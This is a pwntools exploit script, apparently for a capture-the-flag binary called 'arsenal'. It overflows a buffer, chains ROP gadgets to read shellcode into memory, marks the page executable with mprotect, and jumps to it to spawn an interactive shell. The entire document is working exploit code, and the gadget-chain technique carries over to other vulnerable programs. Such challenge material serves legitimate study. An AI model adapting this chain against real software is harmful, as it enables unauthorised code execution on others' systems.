#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF("./arsenal", checksec=False)
p = process(elf.path)
offset = 72

rdi = elf.sym.pop_rdi_ret
rsi = elf.sym.pop_rsi_ret
rdx = elf.sym.pop_rdx_ret
rax = elf.sym.pop_rax_ret
syscall = elf.sym.syscall_ret
ret = elf.sym.ret_gadget

shell = asm(shellcraft.sh())
armory = elf.sym['armory']
page = armory &~0xfff



payload = flat (
    b"A" * offset, 
    p64(rax),p64(0),
    p64(rdi),p64(0),
    p64(rsi),p64(armory),
    p64(rdx),p64(len(shell)),
    p64(syscall),


    p64(rax),p64(10),
    p64(rdi),p64(page),
    p64(rsi),p64(0x1000),
    p64(rdx),p64(7), 
    p64(syscall),p64(armory)

)

p.recvuntil(b"[arsenal] The armory is open -- pick your weapons:")
p.send(payload)
p.sendline(shell)
p.interactive()